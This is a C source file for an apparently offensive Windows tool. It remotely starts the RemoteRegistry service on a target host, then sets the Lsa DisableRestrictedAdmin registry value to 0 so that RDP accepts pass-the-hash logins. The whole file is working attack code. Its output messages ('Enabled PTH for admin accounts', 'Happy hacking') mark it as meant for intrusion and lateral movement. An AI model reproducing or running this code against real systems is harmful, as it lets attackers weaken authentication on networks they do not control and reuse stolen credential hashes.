#include <windows.h>
#include <stdio.h>


#define REG_KEY "System\\CurrentControlSet\\Control\\Lsa"
#define KEY_NAME "DisableRestrictedAdmin"
#define SVC_NAME "RemoteRegistry"

VOID HelpPanel(LPCSTR exeName)
{
	printf("[i] Usage: %s (Hostname OR IP)", exeName);
	return;
}


BOOL CheckRemoteRegistryEnabled(LPCSTR computerName)
{
	SC_HANDLE hSCManager = NULL;
	SC_HANDLE hService = NULL;
	QUERY_SERVICE_CONFIG* pQuerySvcConfig = NULL;
	BOOL bSTATUS = FALSE;

	hSCManager = OpenSCManagerA(computerName, NULL, SC_MANAGER_ALL_ACCESS);

	if (hSCManager == NULL)
	{
		printf("[!] OpenSCManagerA failed with error code: %d\n", GetLastError());
		goto _EndOfFunction;
	}

	printf("[i] Opened handle to remote Service Manager...\n");

	hService = OpenServiceA(
		hSCManager,
		SVC_NAME,
		SERVICE_ALL_ACCESS
	);

	if (hService == NULL)
	{
		printf("[!] OpenServiceA failed with error code: %d\n", GetLastError());
		goto _EndOfFunction;
	}

	printf("[i] Opened handle to service: %s\n", SVC_NAME);

	SERVICE_STATUS SvcStatus = { 0 };
	RtlSecureZeroMemory(&SvcStatus, sizeof(SvcStatus));


	if (QueryServiceStatus(
		hService,
		&SvcStatus) == 0)
	{
		printf("[!] QueryServiceStatus failed with error code: %d\n", GetLastError());
		goto _EndOfFunction;
	}

	if (SvcStatus.dwCurrentState == SERVICE_RUNNING)
	{
		printf("[i] %s service already running on target :)\n", SVC_NAME);
		bSTATUS = TRUE;
		goto _EndOfFunction;
	}

	printf("[i] %s is stopped, querying starttype config...\n", SVC_NAME);

	DWORD pcbBytesNeeded = NULL;

	QueryServiceConfigA(
		hService,
		NULL,
		0,
		&pcbBytesNeeded);

	pQuerySvcConfig = (QUERY_SERVICE_CONFIG*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, pcbBytesNeeded);

	if (QueryServiceConfigA(
		hService,
		pQuerySvcConfig,
		pcbBytesNeeded,
		&pcbBytesNeeded) == 0)
	{
		printf("[!] QueryServiceConfigA failed with error code: %d\n", GetLastError());
		goto _EndOfFunction;
	}

	DWORD originalStartType = pQuerySvcConfig->dwStartType;

	if (originalStartType != SERVICE_DEMAND_START)
	{
		printf("[i] Current start type is different than ON DEMAND\n");
		printf("[i] Switching to manual start\n");
	}

	if (ChangeServiceConfigA(
		hService,
		SERVICE_NO_CHANGE,
		SERVICE_DEMAND_START,
		SERVICE_NO_CHANGE,
		NULL,
		NULL,
		NULL,
		NULL,
		NULL,
		NULL,
		NULL
	) == 0)
	{
		printf("[!] ChangeServiceConfigA failed with error code: %d\n", GetLastError());
		goto _EndOfFunction;
	}

	printf("[i] Changed service start type configuration!\n");

	if (!StartServiceA(
		hService,
		0,
		NULL))
	{
		printf("[!] StartServiceA failed with error code: %d\n", GetLastError());
		goto _EndOfFunction;
	}

	bSTATUS = TRUE;
	printf("[+] STARTED %s :)\n", SVC_NAME);


_EndOfFunction:
	if (hService != NULL)
	{
		CloseServiceHandle(hService);
	}
	if (hSCManager != NULL)
	{
		CloseServiceHandle(hSCManager);
	}
	if (pQuerySvcConfig != NULL)
	{
		HeapFree(GetProcessHeap(), HEAP_ZERO_MEMORY, pQuerySvcConfig);
	}

	return bSTATUS;
}

BOOL EnableRDPForPTH(LPCSTR computerName)
{
	HKEY hKey = NULL;
	LSTATUS     STATUS = NULL;

	/*
	Possible Pitfall:
	RegConnectRegistry requires the Remote Registry service to be running on the remote computer. By default, this service is configured to be started manually. To configure the Remote Registry service to start automatically, run Services.msc and change the Startup Type of the service to Automatic.
	*/

	// we need to check whether the RemoteRegistry service is enabled on the remote machine
	if (!CheckRemoteRegistryEnabled(computerName))
	{
		printf("[!] Failed to query the service status of %s\n", SVC_NAME);
		return FALSE;
	}


	CHAR MachineName[MAX_PATH];
	sprintf_s(MachineName, MAX_PATH, "\\\\%s", computerName);

	printf("[i] Attempting to contact %s's remote registry\n", MachineName);

	if ((STATUS = RegConnectRegistryA(
		MachineName,
		HKEY_LOCAL_MACHINE,
		&hKey
	)) != ERROR_SUCCESS)
	{
		printf("[!] RegConnectRegistryA failed, with error code: %d\n", STATUS);
		return FALSE;
	}

	printf("[i] Opened handle to remote registry editor (HKLM hive)\n");

	HKEY targetKey = NULL;

	if((STATUS = RegOpenKeyExA(
		hKey,
		REG_KEY,
		0,
		KEY_SET_VALUE,
		&targetKey)) != ERROR_SUCCESS)
	{
		printf("[!] RegOpenKeyExA failed with error code: %d\n", STATUS);
		RegCloseKey(hKey);
		return FALSE;
	}

	printf("[i] Opened hanlde to %s key\n", REG_KEY);

	DWORD KeyValue = 0;

	if ((STATUS = RegSetValueExA(
		targetKey,
		KEY_NAME,
		0,
		REG_DWORD,
		&KeyValue,
		sizeof(DWORD)
	)) != ERROR_SUCCESS)
	{
		printf("[!] RegSetValueExA failed with error code: %d\n", STATUS);
		RegCloseKey(targetKey);
		RegCloseKey(hKey);
		return FALSE;
	}

	printf("[i] Enabled PTH for admin accounts...\n");
	printf("[i] Happy hacking\n");
	RegCloseKey(targetKey);
	RegCloseKey(hKey);
	return TRUE;

}

int main(int argc, char* argv[])
{
	if (argc != 2)
	{
		HelpPanel(argv[0]);
		return EXIT_FAILURE;
	}

	if (!EnableRDPForPTH(argv[1]))
	{
		printf("[!] Something failed...\n");
		return EXIT_FAILURE;
	}

	printf("[i] Remember to revert config after RDP session...\n");

	return EXIT_SUCCESS;

}